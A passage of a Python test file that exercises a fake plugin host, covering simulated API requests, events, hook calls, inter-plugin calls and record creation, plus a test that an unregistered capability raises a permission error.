        "/api/plugins/demo-plugin/sessions/alpha",
        data={"title": "alpha"},
        query={"page": 2},
        headers={"X-Trace-Id": "trace-1"},
        path_params={"session_id": "alpha"},
    )
    event = host.event("node.online", {"node_uuid": "node-1"}, source_plugin="node-manager")
    hook_call = host.hook_call("auth.challenge", {"method": "totp"})
    api_call = host.plugin_api_call("list_tools", {"limit": 10}, caller_plugin_id="agent-core")

    ctx = host.context()
    created = ctx.data.repository("Session").create(
        CreateRecord({"id": "alpha", "status": "queued"}),
        idempotency_key="session-alpha",
    )

    assert request.method == "POST"
    assert json.loads(request.body.decode("utf-8")) == {"title": "alpha"}
    assert request.GET == {"page": 2}
    assert request.user_id == 12
    assert event.timestamp == 1_800_000_000
    assert hook_call.user_id == 12
    assert api_call.caller_plugin_id == "agent-core"
    assert ctx.data.repository("Session").get(key=created.key).fields["status"] == "queued"
    assert host.next_uuid("task") == FakeHost(plugin_id="demo-plugin").seed_random(99).next_uuid("task")
    assert host.next_uuid("task") != FakeHost(plugin_id="demo-plugin").seed_random(99).next_uuid("task")
    assert len(host.gateway.fixtures) == 4


def test_fake_host_rejects_unknown_capability():
    """验证调用未注册能力时 FakeHost 抛出权限错误。"""
    host = FakeHost(plugin_id="demo-plugin")

    with pytest.raises(PermissionError, match="未注册能力"):
        host.gateway.call("missing.capability")
